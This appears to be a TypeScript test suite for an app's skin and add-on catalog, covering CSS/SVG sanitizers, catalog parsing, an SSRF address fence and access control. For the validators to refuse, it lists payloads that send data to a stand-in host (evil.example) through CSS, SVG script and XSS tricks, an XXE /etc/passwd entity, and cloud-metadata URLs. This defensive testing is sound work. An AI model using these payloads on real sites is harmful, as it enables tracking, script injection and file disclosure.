// Hardened Zero-hosting Catalog & dynamic zero-restart Skins (server/catalog.ts, server/skin.ts):
//   - Owner-only access (agents, viewers, family, unauthenticated refused)
//   - Exact 40-char commit SHA pinning + per-file & bundle SHA-256 verification BEFORE any disk write
//   - Single-pass O(n) CSS tokenizer & SVG validator with 256 KB text cap, BOM-free strict UTF-8 decoding,
//     charset=utf-8 HTTP headers on skin routes, and sandbox CSP on SVGs
//   - Token isolation (BWOS_CATALOG_TOKEN only to https://api.github.com), HTTPS-only, unpooled connect-time IPv4/IPv6
//     global-unicast fence, redirect refusal, and 30s overall deadline
//   - Add-on installs OFF by default behind catalog.allowAddonInstalls, official-only v1 gate, consent & skin installs
//     bound to exact commit + sha256, exclusive locks before first await, manual/symlinked folder guards, POST refresh,
//     and 24h offline install cache ceiling
import assert from "node:assert/strict";
import type { ChildProcess } from "node:child_process";
import { createHash } from "node:crypto";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, test } from "node:test";
import { blockedCatalogIp, computeBundleSha256, parseCatalogDocument, validateCustomCatalogUrl, type PinnedFile } from "../server/catalog.ts";
import { decodeStrictUtf8, MAX_SKIN_TEXT_BYTES, validateSkinCss, validateSkinSvg } from "../server/skin.ts";
import { AGENT_KEY, TOKEN, client, configure, fakeDist, sandbox, start, stop } from "./helpers.ts";

const servers: ChildProcess[] = [];
const cleanups: (() => Promise<void> | void)[] = [];
after(async () => {
  for (const s of servers) await stop(s);
  for (const fn of cleanups) await fn();
});

const PINNED_COMMIT = "50d3aa21b4f8c9e0123456789abcdef012345678";
const OTHER_COMMIT = "99d3aa21b4f8c9e0123456789abcdef012345678";
const sha256 = (s: string | Buffer) => createHash("sha256").update(s).digest("hex");

function pinEntry(basePath: string, filesMap: Record<string, string | Buffer>) {
  const files: PinnedFile[] = Object.entries(filesMap).map(([rel, body]) => ({
    path: rel,
    sha256: sha256(typeof body === "string" ? Buffer.from(body, "utf8") : body),
  }));
  const bundleSha = computeBundleSha256(files);
  const served: Record<string, Buffer> = {};
  for (const [rel, body] of Object.entries(filesMap)) {
    served[`/${basePath}/${rel}`] = typeof body === "string" ? Buffer.from(body, "utf8") : body;
  }
  return { files, sha256: bundleSha, served };
}

function makeFakeRepoCopy(): string {
  const dir = mkdtempSync(join(tmpdir(), "bwos-catalog-repo-"));
  cleanups.push(() => rmSync(dir, { recursive: true, force: true }));
  const addonsDir = join(dir, "addons");
  mkdirSync(join(addonsDir, "branch-only"), { recursive: true });
  writeFileSync(join(addonsDir, "branch-only", "addon.ts"), "export default { id: 'branch-only' };\n");
  writeFileSync(join(addonsDir, "defs.ts"), `import type { AddonDef } from "../src/lib/addon.ts";\nimport branchOnly from "./branch-only/addon.ts";\nexport const ADDON_DEFS = [\n  branchOnly,\n] as const satisfies readonly AddonDef[];\n`);
  writeFileSync(join(addonsDir, "client.ts"), `import type { AddonClient } from "../src/lib/addon.ts";\nexport const ADDON_CLIENTS = [\n] as const satisfies readonly AddonClient[];\n`);
  writeFileSync(join(addonsDir, "ui.ts"), `import type { AddonUi } from "../src/lib/addon-ui.ts";\nexport const ADDON_UIS: readonly AddonUi[] = [\n];\n`);
  writeFileSync(join(addonsDir, "server.ts"), `import type { ServerAddon } from "../server/addon-kit.ts";\nexport const SERVER_ADDONS: readonly ServerAddon[] = [\n];\n`);
  return dir;
}

function makeCatalogFixture() {
  const slate = pinEntry("skins/midnight-slate", {
    "skin.json": JSON.stringify({
      name: "Midnight Slate",
      defaultTheme: "dark",
      logo: "logo.svg",
      favicon: "logo.svg",
      themeColor: { dark: "#0c1118", light: "#f4f7fb" },
      radius: { sm: "4px", md: "8px", lg: "12px", pill: "999px" },
    }),
    "skin.css": ":root { --bg-0: #0c1118; --bg-1: #121a24; --signal: #38bdf8; --signal-rgb: 56, 189, 248; }\n",
    "logo.svg": '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 16 16"><circle cx="8" cy="8" r="6" fill="#38bdf8"/></svg>',
  });
  const broken = pinEntry("skins/broken-skin", {
    "skin.json": JSON.stringify({ name: "Broken", defaultTheme: "sepia" }),
  });
  const trackerCss = pinEntry("skins/tracker-css", {
    "skin.json": JSON.stringify({ name: "Tracker CSS", defaultTheme: "dark" }),
    "skin.css": 'a{content:"/*"} b{background:url(https://evil.example/x.png)} c{content:"*/"}\n',
  });
  // from somebody else, off the official list: one that's only colors, and one that also hides a button
  const sentIn = pinEntry("skins/sent-in", {
    "skin.json": JSON.stringify({ name: "Sent In", defaultTheme: "dark", radius: { sm: "8px" } }),
    "skin.css": ':root {\n  --bg-0: #0c1a18;\n  --signal-soft: rgba(95, 211, 165, 0.16);\n  --hazard: linear-gradient(90deg, #c85a32, #e07a52);\n  --ui: "Helvetica Neue", sans-serif;\n}\n:root[data-theme="light"] {\n  --bg-0: #e6f0ec;\n}\n',
  });
  const hidesNo = pinEntry("skins/hides-no", {
    "skin.json": JSON.stringify({ name: "Hides No", defaultTheme: "dark" }),
    "skin.css": ":root {\n  --bg-0: #0c1a18;\n}\n.ap-btn\n{\ndisplay:\nnone}\n",
  });
  const charsetCss = pinEntry("skins/charset-css", {
    "skin.json": JSON.stringify({ name: "Charset CSS", defaultTheme: "dark" }),
    "skin.css": '@charset "shift_jis"; a{content:"Ã\\"} b{background:url(//evil.example/x.png)} c{content:"Ã\\"}',
  });
  const bomCss = pinEntry("skins/bom-css", {
    "skin.json": JSON.stringify({ name: "BOM CSS", defaultTheme: "dark" }),
    "skin.css": Buffer.concat([Buffer.from([0xfe, 0xff]), Buffer.from(":root { --signal: #fff; }", "utf8")]),
  });
  const invalidUtf8Css = pinEntry("skins/bad-utf8", {
    "skin.json": JSON.stringify({ name: "Bad UTF8", defaultTheme: "dark" }),
    "skin.css": Buffer.from([0x3a, 0x72, 0x6f, 0x6f, 0x74, 0x80, 0x81]),
  });
  const trackerSvg = pinEntry("skins/tracker-svg", {
    "skin.json": JSON.stringify({ name: "Tracker SVG", logo: "logo.svg" }),
    "logo.svg": '<svg xmlns="http://www.w3.org/2000/svg"><a><set attributeName="href" to="java&#9;script:alert(1)"/><text y="20">x</text></a></svg>',
  });
  const tamperedSkin = pinEntry("skins/tampered-skin", {
    "skin.json": JSON.stringify({ name: "Tampered", defaultTheme: "dark" }),
    "skin.css": ":root { --signal: #22c55e; }\n",
  });
  tamperedSkin.served["/skins/tampered-skin/skin.css"] = Buffer.from(":root { --signal: #ef4444; }\n", "utf8");

  const hello = pinEntry("addons/hello", {
    "addon.json": JSON.stringify({
      id: "hello",
      name: "Hello Starter",
      version: "1.0.0",
      description: "Minimal reference add-on.",
      author: "Bruce Works",
      category: "Starter",
      verified: true,
      permissions: ["Adds a read-only demo route"],
      entry: { defs: "addon.ts", client: "client.ts", ui: "ui.tsx", server: "server.ts" },
    }),
    "addon.ts": "export default { id: 'hello' };\n",
    "client.ts": "export default { id: 'hello' };\n",
    "ui.tsx": "export default { id: 'hello' };\n",
    "server.ts": "export default { id: 'hello', mount() {} };\n",
  });
  const communityAddon = pinEntry("addons/community-mod", {
    "addon.json": JSON.stringify({
      id: "community-mod",
      name: "Community Mod",
      version: "1.0.0",
      description: "Third-party add-on (must be refused in v1).",
      entry: { server: "server.ts" },
    }),
    "server.ts": "export default { id: 'community-mod', mount() {} };\n",
  });
  const unsafeEnv = pinEntry("addons/unsafe-env", {
    "addon.json": JSON.stringify({
      id: "unsafe-env",
      name: "Unsafe Env",
      version: "1.0.0",
      description: "Reads process.env directly.",
      entry: { server: "server.ts" },
    }),
    "server.ts": "export default { id: 'unsafe-env', mount() { return process.env.SECRET; } };\n",
  });
  const tamperedAddon = pinEntry("addons/tampered-addon", {
    "addon.json": JSON.stringify({
      id: "tampered-addon",
      name: "Tampered Add-on",
      version: "1.0.0",
      description: "Tampered bytes.",
      entry: { server: "server.ts" },
    }),
    "server.ts": "export default { id: 'tampered-addon', mount() {} };\n",
  });
  tamperedAddon.served["/addons/tampered-addon/server.ts"] = Buffer.from("export default { id: 'tampered-addon', mount() { /* modified */ } };\n", "utf8");

  const catalogDoc = {
    version: 1,
    updatedAt: "2026-12-06T00:00:00Z",
    skins: [
      { id: "midnight-slate", name: "Midnight Slate", description: "Deep slate theme with crisp cyan signal.", author: "Bruce Works", version: "1.0.0", official: true, commit: PINNED_COMMIT, sha256: slate.sha256, defaultTheme: "dark", swatches: ["#0c1118", "#121a24", "#e6edf5", "#38bdf8"], tags: ["dark", "cool"], path: "skins/midnight-slate", files: slate.files },
      { id: "broken-skin", name: "Broken Skin", description: "Invalid skin.json.", version: "1.0.0", official: true, commit: PINNED_COMMIT, sha256: broken.sha256, path: "skins/broken-skin", files: broken.files },
      { id: "tracker-css", name: "Tracker CSS", description: "Comment-in-string CSS bypass.", version: "1.0.0", official: false, commit: PINNED_COMMIT, sha256: trackerCss.sha256, path: "skins/tracker-css", files: trackerCss.files },
      { id: "sent-in", name: "Sent In", description: "Colors.", author: "June P.", version: "1.0.0", official: false, commit: PINNED_COMMIT, sha256: sentIn.sha256, path: "skins/sent-in", files: sentIn.files },
      { id: "hides-no", name: "Hides No", description: "Colors, it says.", author: "Dev O.", version: "1.0.0", official: false, commit: PINNED_COMMIT, sha256: hidesNo.sha256, path: "skins/hides-no", files: hidesNo.files },
      { id: "charset-css", name: "Charset CSS", description: "Shift_JIS charset smuggling.", version: "1.0.0", official: false, commit: PINNED_COMMIT, sha256: charsetCss.sha256, path: "skins/charset-css", files: charsetCss.files },
      { id: "bom-css", name: "BOM CSS", description: "UTF-16 BOM.", version: "1.0.0", official: false, commit: PINNED_COMMIT, sha256: bomCss.sha256, path: "skins/bom-css", files: bomCss.files },
      { id: "bad-utf8", name: "Bad UTF8", description: "Invalid UTF-8 bytes.", version: "1.0.0", official: false, commit: PINNED_COMMIT, sha256: invalidUtf8Css.sha256, path: "skins/bad-utf8", files: invalidUtf8Css.files },
      { id: "tracker-svg", name: "Tracker SVG", description: "SMIL SVG bypass.", version: "1.0.0", official: false, commit: PINNED_COMMIT, sha256: trackerSvg.sha256, path: "skins/tracker-svg", files: trackerSvg.files },
      { id: "tampered-skin", name: "Tampered Skin", description: "Served bytes differ from pinned sha256.", version: "1.0.0", official: true, commit: PINNED_COMMIT, sha256: tamperedSkin.sha256, path: "skins/tampered-skin", files: tamperedSkin.files },
      { id: "host", name: "Spoof Host", description: "Reserved id.", version: "1.0.0", official: true, commit: PINNED_COMMIT, sha256: slate.sha256, path: "skins/midnight-slate", files: slate.files },
      { id: "unpinned-skin", name: "Unpinned", description: "Uses branch main.", version: "1.0.0", official: true, commit: "main", sha256: slate.sha256, path: "skins/midnight-slate", files: slate.files },
    ],
    addons: [
      { id: "hello", name: "Hello Starter", description: "Minimal reference add-on.", author: "Bruce Works", version: "1.0.0", category: "Starter", official: true, commit: PINNED_COMMIT, sha256: hello.sha256, permissions: ["Adds a read-only demo route"], path: "addons/hello", files: hello.files },
      { id: "community-mod", name: "Community Mod", description: "Non-official add-on.", author: "Someone Else", version: "1.0.0", category: "Community", official: false, commit: PINNED_COMMIT, sha256: communityAddon.sha256, path: "addons/community-mod", files: communityAddon.files },
      { id: "unsafe-env", name: "Unsafe Env", description: "Reads process.env directly.", version: "1.0.0", official: true, commit: PINNED_COMMIT, sha256: unsafeEnv.sha256, path: "addons/unsafe-env", files: unsafeEnv.files },
      { id: "tampered-addon", name: "Tampered Add-on", description: "Checksum mismatch.", version: "1.0.0", official: true, commit: PINNED_COMMIT, sha256: tamperedAddon.sha256, path: "addons/tampered-addon", files: tamperedAddon.files },
      { id: "unpinned-addon", name: "Unpinned Add-on", description: "Uses latest.", version: "1.0.0", official: true, commit: "latest", sha256: hello.sha256, path: "addons/hello", files: hello.files },
    ],
  };

  return {
    digests: {
      slate: slate.sha256,
      broken: broken.sha256,
      trackerCss: trackerCss.sha256,
      sentIn: sentIn.sha256,
      hidesNo: hidesNo.sha256,
      charsetCss: charsetCss.sha256,
      bomCss: bomCss.sha256,
      badUtf8: invalidUtf8Css.sha256,
      trackerSvg: trackerSvg.sha256,
      tamperedSkin: tamperedSkin.sha256,
      hello: hello.sha256,
      community: communityAddon.sha256,
      unsafeEnv: unsafeEnv.sha256,
      tamperedAddon: tamperedAddon.sha256,
    },
    files: {
      "/catalog.json": Buffer.from(JSON.stringify(catalogDoc), "utf8"),
      ...slate.served,
      ...broken.served,
      ...trackerCss.served,
      ...sentIn.served,
      ...hidesNo.served,
      ...charsetCss.served,
      ...bomCss.served,
      ...invalidUtf8Css.served,
      ...trackerSvg.served,
      ...tamperedSkin.served,
      ...hello.served,
      ...communityAddon.served,
      ...unsafeEnv.served,
      ...tamperedAddon.served,
    },
  };
}

async function startCatalogServer(files: Record<string, Buffer>) {
  let down = false;
  let redirectTo: string | null = null;
  let stream: number | null = null; // answer with this status, then keep sending a body until the client hangs up
  let streaming = 0;
  let delayPathPrefix: string | null = null;
  let delayMs = 0;
  const requests: { path: string; ref: string | null; auth: string | undefined }[] = [];
  const srv = createServer((req, res) => {
    const u = new URL(req.url!, "http://127.0.0.1");
    requests.push({ path: u.pathname, ref: u.searchParams.get("ref"), auth: req.headers.authorization });
    if (redirectTo) {
      res.writeHead(302, { location: redirectTo }).end();
      return;
    }
    if (stream) {
      res.writeHead(stream, { "content-type": "text/plain", ...(stream === 302 ? { location: "/elsewhere" } : {}) });
      streaming++;
      const t = setInterval(() => res.write("x".repeat(4096)), 10);
      res.on("close", () => { clearInterval(t); streaming--; });
      return;
    }
    if (down) { res.writeHead(503).end("offline"); return; }
    const send = () => {
      if (!Object.hasOwn(files, u.pathname)) { res.writeHead(404).end("not found"); return; }
      res.writeHead(200, { "content-type": u.pathname.endsWith(".json") ? "application/json" : "application/octet-stream" });
      res.end(files[u.pathname]);
    };
    if (delayPathPrefix && delayMs > 0 && u.pathname.startsWith(delayPathPrefix)) {
      setTimeout(send, delayMs);
    } else {
      send();
    }
  });
  await new Promise<void>((r) => srv.listen(0, "127.0.0.1", r));
  cleanups.push(() => new Promise<void>((r) => srv.close(() => r())));
  const addr = srv.address() as { port: number };
  return {
    base: `http://127.0.0.1:${addr.port}`,
    requests,
    setDown: (v: boolean) => { down = v; },
    setRedirect: (url: string | null) => { redirectTo = url; },
    setStream: (status: number | null) => { stream = status; },
    streaming: () => streaming,
    setDelay: (prefix: string | null, ms = 0) => { delayPathPrefix = prefix; delayMs = ms; },
  };
}

test("skin CSS/SVG validators: charset/BOM/UTF-8, Round 1+2 bypasses, and O(n) DoS timing under 250ms", () => {
  // Clean CSS & UTF-8 @charset pass
  assert.deepEqual(validateSkinCss('@charset "utf-8"; /* https://example.com */\n:root { --bg-0: #0b1017; --signal: #38bdf8; --hazard: linear-gradient(90deg, #0284c7, #38bdf8); }'), []);
  assert.deepEqual(validateSkinCss('.hero { background: url("bg.png"); }', { allowedFiles: new Set(["bg.png"]) }), []);
  assert.deepEqual(validateSkinCss(".hero { background: url(bg.png); }", { allowedFiles: new Set(["bg.png"]) }), []);
  assert.deepEqual(validateSkinCss(".mark { clip-path: url(#badge-clip); }"), []);
  assert.deepEqual(validateSkinCss('a { content: "/* safe text */"; }'), []);
  const exampleCss = readFileSync(join(import.meta.dirname, "..", "skins", "example-soft", "skin.css"), "utf8");
  assert.deepEqual(validateSkinCss(exampleCss), []);

  // Strict UTF-8 + BOM refusal
  assert.equal(decodeStrictUtf8(Buffer.from(":root{}", "utf8"), "skin.css").ok, true);
  assert.equal(decodeStrictUtf8(Buffer.from([0xfe, 0xff, 0x00, 0x61]), "skin.css").ok, false, "UTF-16 BE BOM refused");
  assert.equal(decodeStrictUtf8(Buffer.from([0xff, 0xfe, 0x61, 0x00]), "skin.css").ok, false, "UTF-16 LE BOM refused");
  assert.equal(decodeStrictUtf8(Buffer.from([0x00, 0x00, 0xfe, 0xff]), "skin.css").ok, false, "UTF-32 BE BOM refused");
  assert.equal(decodeStrictUtf8(Buffer.from([0xef, 0xbb, 0xbf, 0x61]), "skin.css").ok, false, "UTF-8 BOM refused");
  assert.equal(decodeStrictUtf8(Buffer.from([0x80, 0x81, 0xff]), "skin.css").ok, false, "invalid UTF-8 refused");

  // Round 1 + Round 2 CSS bypass payloads (all MUST be refused)
  const badCss = [
    'a{content:"/*"} b{background:url(https://evil.example/x.png)} c{content:"*/"}',
    '@charset "/*"; @import url(https://evil.example/x.css); a{content:"*/"}',
    'a{content:"/*"} a[href^="/os/share/a"]{background:url(//evil.example/a)} c{content:"*/"}',
    '@charset "shift_jis"; a{content:"Ã\\"} b{background:url(//evil.example/x.png)} c{content:"Ã\\"}',
    '@charset "iso-8859-1"; :root { --signal: #fff; }',
    '\uFEFF:root { --signal: #fff; }',
    ':root { background-image: -moz-image-set("../../os/api/x" 1x); }',
    ':root { background: url(https://evil.example/px.png); }',
    ':root { background: url("http://evil.example/px.png"); }',
    ':root { background: url(//evil.example/px.png); }',
    ':root { background: url("data:image/svg+xml,<svg/>"); }',
    ':root { background: url("../secret.png"); }',
    ':root { background: url("/os/api/config"); }',
    '@import "https://evil.example/a.css";',
    '@import url("https://evil.example/a.css");',
    '@import "local.css";',
    '@font-face { font-family: Evil; src: url("https://evil.example/f.woff2"); }',
    ':root { background: \\75 rl(https://evil.example/escaped.png); }',
    '@\\69 mport "https://evil.example/escaped.css";',
    ':root { background: url("h\\74 tps:\\/\\/evil.example/slash.png"); }',
    ':root { background: /*comment*/url(https://evil.example/c.png); }',
    ':root { background-image: image-set("https://evil.example/a.png" 1x); }',
    ':root { background-image: -webkit-image-set("//evil.example/a.png" 1x); }',
    ':root { background-image: image("https://evil.example/a.png"); }',
    ':root { background-image: src("https://evil.example/a.png"); }',
    ':root { background-image: url(/*c*/bg.png); }',
    ':root { width: expression(alert(1)); }',
    ':root { -moz-binding: url("x.svg"); }',
    ':root { /* unclosed comment',
    ':root { content: "unclosed string; }',
    ':root { content: "line1\nline2"; }',
    ':root { content: "\\d800"; }',
    ':root { content: "\\0"; }',
    ':root { content: "x"; \\',
  ];
  for (const css of badCss) {
    assert.ok(validateSkinCss(css, { allowedFiles: new Set(["bg.png"]) }).length > 0, `expected refusal for CSS: ${css}`);
  }
  assert.ok(validateSkinCss('.x { background: url("missing.png"); }', { allowedFiles: new Set(["bg.png"]) }).length > 0);

  // Clean SVG (including leading UTF-8 <?xml?> declaration) passes
  assert.deepEqual(validateSkinSvg('<?xml version="1.0" encoding="UTF-8"?>\n<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 16 16"><circle cx="8" cy="8" r="6"/></svg>'), []);

  // Unsafe SVGs refused (Round 1 + Round 2 Part 1 & Part 2 samples)
  const badSvg = [
    '<svg><a><set attributeName="href" to="java&#9;script:alert(1)"/><text y="20">x</text></a></svg>',
    '<svg><style>@import "//evil.example/x.css";</style ></svg>',
    '<svg><style>@import "https://evil.example/x.css";',
    '<svg><x:style xmlns:x="http://www.w3.org/2000/svg">@import "https://evil.example/x.css";</x:style></svg>',
    '<svg><rect fill="u\\72l(//evil.example/x.svg#p)"/></svg>',
    '<svg><rect fill="//evil.example/x.svg#p"/></svg>',
    '<x:script xmlns:x="http://www.w3.org/2000/svg">alert(1)</x:script>',
    '<svg><x:set attributeName="href" to="javascript:alert(1)"/></svg>',
    '<?xml version="1.0" encoding="shift_jis"?><svg/>',
    '<?xml-stylesheet type="text/css" href="https://evil.example/x.css"?><svg/>',
    '<svg><?pi foo?></svg>',
    '<svg xmlns="http://www.w3.org/2000/svg"><image href="https://evil.example/px.png"/></svg>',
    '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"><image xlink:href="//evil.example/px.png"/></svg>',
    '<svg xmlns="http://www.w3.org/2000/svg" xmlns:x="http://www.w3.org/1999/xlink"><image x:href="//evil.example/px.png"/></svg>',
    '<svg xmlns="http://www.w3.org/2000/svg" xml:base="https://evil.example/"><circle r="1"/></svg>',
    '<svg xmlns="http://www.w3.org/2000/svg"><image href="&#104;ttps://evil.example/px.png"/></svg>',
    '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>',
    '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><circle r="1"/></svg>',
    '<svg xmlns="http://www.w3.org/2000/svg"><style>a{content:"/*"} b{background:url(https://evil.example/x.png)} c{content:"*/"}</style></svg>',
    '<svg xmlns="http://www.w3.org/2000/svg"><style><![CDATA[@import "https://evil.example/a.css";]]></style></svg>',
    '<svg xmlns="http://www.w3.org/2000/svg"><foreignObject><div>hi</div></foreignObject></svg>',
    '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg/>',
  ];
  for (const svg of badSvg) {
    assert.ok(validateSkinSvg(svg).length > 0, `expected refusal for SVG: ${svg}`);
  }

  // Round 2 Part 1 DoS / quadratic regression tests: every worst-case payload near or over the 256 KB cap MUST refuse in < 250ms
  const dosCases: { name: string; run: () => string[] }[] = [
    { name: "svg repeated unclosed <style>", run: () => validateSkinSvg("<svg>" + "<style>".repeat(30_000) + "</svg>") },
    { name: "svg repeated unclosed <style tag", run: () => validateSkinSvg("<style ".repeat(30_000)) },
    { name: "svg repeated unclosed url(", run: () => validateSkinSvg("url( ".repeat(40_000)) },
    { name: "svg repeated unclosed CDATA", run: () => validateSkinSvg("<![CDATA[".repeat(25_000)) },
    { name: "svg spaces after <", run: () => validateSkinSvg("<" + " ".repeat(200_000) + "x") },
    { name: "css deep nested image-set(", run: () => validateSkinCss("a{b:" + "image-set(".repeat(18_000) + ")".repeat(18_000) + "}") },
    { name: "css over 256 KB cap", run: () => validateSkinCss("a{color:red}".repeat(25_000)) },
    { name: "svg over 256 KB cap", run: () => validateSkinSvg("<svg>" + "<g/>".repeat(70_000) + "</svg>") },
  ];
  for (const c of dosCases) {
    const t0 = performance.now();
    const errs = c.run();
    const ms = performance.now() - t0;
    assert.ok(ms < 250, `${c.name} took ${ms.toFixed(1)}ms (must stay < 250ms)`);
    if (c.name !== "svg spaces after <") {
      assert.ok(errs.length > 0, `${c.name} must be refused`);
    }
  }
  assert.equal(MAX_SKIN_TEXT_BYTES, 256 * 1024);
});

test("parseCatalogDocument rejects duplicate IDs, >200 lists, reserved IDs, file/folder case collisions, and unpinned refs", () => {
  const f = [{ path: "skin.json", sha256: sha256('{"name":"X"}') }];
  const goodSha = computeBundleSha256(f);
  const caseFiles = [
    { path: "skin.json", sha256: sha256('{"name":"X"}') },
    { path: "Logo.svg", sha256: sha256("<svg/>") },
    { path: "logo.svg", sha256: sha256("<svg/>") },
  ];
  const prefixFiles = [
    { path: "skin.json", sha256: sha256('{"name":"X"}') },
    { path: "assets.svg/icon.svg", sha256: sha256("<svg/>") },
    { path: "Assets.svg", sha256: sha256("<svg/>") },
  ];
  const parsed = parseCatalogDocument({
    version: 1,
    skins: [
      { id: "ok-skin", name: "Ok", commit: PINNED_COMMIT, sha256: goodSha, path: "skins/ok", files: f },
      { id: "host", name: "Reserved Host", commit: PINNED_COMMIT, sha256: goodSha, path: "skins/ok", files: f },
      { id: "builtin", name: "Reserved Builtin", commit: PINNED_COMMIT, sha256: goodSha, path: "skins/ok", files: f },
      { id: "default", name: "Reserved Default", commit: PINNED_COMMIT, sha256: goodSha, path: "skins/ok", files: f },
      { id: "case-clash", name: "Case Clash", commit: PINNED_COMMIT, sha256: computeBundleSha256(caseFiles), path: "skins/ok", files: caseFiles },
      { id: "prefix-clash", name: "Prefix Clash", commit: PINNED_COMMIT, sha256: computeBundleSha256(prefixFiles), path: "skins/ok", files: prefixFiles },
      { id: "branch-ref", name: "Bad", commit: "main", sha256: goodSha, path: "skins/ok", files: f },
      { id: "latest-ref", name: "Bad", commit: "latest", sha256: goodSha, path: "skins/ok", files: f },
      { id: "short-sha", name: "Bad", commit: PINNED_COMMIT.slice(0, 12), sha256: goodSha, path: "skins/ok", files: f },
      { id: "bad-bundle", name: "Bad", commit: PINNED_COMMIT, sha256: "f".repeat(64), path: "skins/ok", files: f },
      { id: "no-file-hash", name: "Bad", commit: PINNED_COMMIT, sha256: goodSha, path: "skins/ok", files: ["skin.json"] },
    ],
    addons: [],
  });
  assert.deepEqual(parsed.skins.map((s) => s.id), ["ok-skin"]);

  // Duplicate skin & add-on IDs throw (fail closed)
  assert.throws(() => parseCatalogDocument({
    version: 1,
    skins: [
      { id: "dup", name: "One", commit: PINNED_COMMIT, sha256: goodSha, path: "skins/a", files: f },
      { id: "dup", name: "Two", commit: OTHER_COMMIT, sha256: goodSha, path: "skins/b", files: f },
    ],
    addons: [],
  }), /Duplicate skin id/);

  const af = [{ path: "addon.json", sha256: sha256('{"id":"dup"}') }];
  const aSha = computeBundleSha256(af);
  assert.throws(() => parseCatalogDocument({
    version: 1,
    skins: [],
    addons: [
      { id: "dup", name: "One", official: true, commit: PINNED_COMMIT, sha256: aSha, path: "addons/a", files: af },
      { id: "dup", name: "Two", official: true, commit: OTHER_COMMIT, sha256: aSha, path: "addons/b", files: af },
    ],
  }), /Duplicate add-on id/);

  // Lists over 200 are refused rather than silently sliced
  const tooMany = Array.from({ length: 201 }, (_, i) => ({ id: `skin-${i}`, name: `S${i}`, commit: PINNED_COMMIT, sha256: goodSha, path: "skins/ok", files: f }));
  assert.throws(() => parseCatalogDocument({ version: 1, skins: tooMany, addons: [] }), /maximum allowed length/);
});

test("custom catalog URL & IP fence enforces HTTPS only, global-unicast IPv6, and blocks loopback/LAN/Tailscale/metadata", () => {
  const prev = process.env.BWOS_CATALOG_STRICT_FENCE;
  process.env.BWOS_CATALOG_STRICT_FENCE = "1";
  try {
    assert.equal(validateCustomCatalogUrl("https://catalog.example.com/catalog.json").origin, "https://catalog.example.com");
    const refused = [
      "http://catalog.example.com/catalog.json",
      "http://127.0.0.1:8080/catalog.json",
      "https://user:pass@catalog.example.com/catalog.json",
      "https://127.0.0.1/catalog.json",
      "https://[::1]/catalog.json",
      "https://localhost/catalog.json",
      "https://mybox.local/catalog.json",
      "https://192.168.1.10/catalog.json",
      "https://10.0.0.5/catalog.json",
      "https://172.16.0.5/catalog.json",
      "https://100.64.0.5/catalog.json",
      "https://169.254.169.254/latest/meta-data",
      "https://metadata.google.internal/catalog.json",
      "https://[fc00::1]/catalog.json",
      "https://[fec0::1]/catalog.json",
      "https://[2001:db8::1]/catalog.json",
      "https://[::ffff:127.0.0.1]/catalog.json",
    ];
    for (const url of refused) {
      assert.throws(() => validateCustomCatalogUrl(url), `expected URL refusal: ${url}`);
    }
    for (const ip of ["127.0.0.1", "192.168.50.1", "100.64.0.1", "169.254.169.254", "::1", "fd12::1", "fec0::1", "2001:db8::1", "2001::1", "2002:7f00:1::1", "3fff::1", "100::1", "::ffff:10.0.0.1"]) {
      assert.equal(blockedCatalogIp(ip), true, `expected blocked IP: ${ip}`);
    }
    assert.equal(blockedCatalogIp("1.1.1.1"), false);
    assert.equal(blockedCatalogIp("2606:4700:4700::1111"), false);
  } finally {
    if (prev === undefined) delete process.env.BWOS_CATALOG_STRICT_FENCE;
    else process.env.BWOS_CATALOG_STRICT_FENCE = prev;
  }
});

test("catalog auth, token isolation, origin-only source, POST refresh, charset headers, pin binding, symlink/manual guards, and cache age", async () => {
  const fixture = makeCatalogFixture();
  const cat = await startCatalogServer(fixture.files);
  const box = await sandbox();
  const repoCopy = makeFakeRepoCopy();
  configure(box, (c) => {
    c.updates = { managed: false };
  });
  const srv = await start(box, {
    BWOS_DIST: fakeDist(box),
    BWOS_CATALOG_URL: `${cat.base}/catalog.json?secret=do-not-leak#frag`,
    BWOS_CATALOG_TOKEN: "ghp_secret_must_never_go_to_custom_url_0000",
    BWOS_CATALOG_REPO_ROOT: repoCopy,
    BWOS_CATALOG_ALLOW_TEST_SOURCE: "1",
    BWOS_CATALOG_NO_BUILD: "1",
    BWOS_USERS: "viewer:viewer:v-tok-0000000000000000000000,family:family:f-tok-0000000000000000000000",
  });
  servers.push(srv);
  const api = client(box);

  // 1. Owner-only access (including POST /refresh)
  assert.equal((await fetch(`${box.base}/os/api/catalog`, { headers: { authorization: `Bearer ${AGENT_KEY}` } })).status, 403);
  assert.equal((await fetch(`${box.base}/os/api/catalog`, { headers: { authorization: `Bearer ${AGENT_KEY}`, cookie: `bwos=${TOKEN}` } })).status, 403);
  assert.equal((await fetch(`${box.base}/os/api/catalog`, { headers: { cookie: "bwos=v-tok-0000000000000000000000" } })).status, 403);
  assert.equal((await fetch(`${box.base}/os/api/catalog`, { headers: { cookie: "bwos=f-tok-0000000000000000000000" } })).status, 403);
  assert.equal((await fetch(`${box.base}/os/api/catalog/refresh`, { method: "POST", headers: { cookie: "bwos=v-tok-0000000000000000000000" } })).status, 403);

  // 2. Origin-only source label (no path/query/fragment in response or disk cache); BWOS_CATALOG_TOKEN NEVER sent
  const first = await api.get("/os/api/catalog");
  assert.equal(first.status, 200);
  assert.equal(first.data.offline, false);
  assert.equal(first.data.source, cat.base, "source label must show origin only");
  const rawCache = readFileSync(join(box.dir, "data", "catalog-cache.json"), "utf8");
  assert.equal(rawCache.includes("do-not-leak"), false);
  assert.ok(cat.requests.length > 0 && cat.requests.every((r) => r.auth === undefined), "BWOS_CATALOG_TOKEN must never be sent to custom catalog.url");
  assert.ok(first.data.skins.some((s: any) => s.id === "midnight-slate" && s.commit === PINNED_COMMIT && s.official === true));
  assert.equal(first.data.skins.some((s: any) => s.id === "host"), false);
  assert.equal(first.data.skins.some((s: any) => s.id === "unpinned-skin"), false);
  assert.equal(first.data.canInstallAddons, false);

  // 3. GET ?refresh=1 does NOT refetch; POST /refresh DOES
  const reqCountBeforeGet = cat.requests.length;
  await api.get("/os/api/catalog?refresh=1");
  assert.equal(cat.requests.length, reqCountBeforeGet);

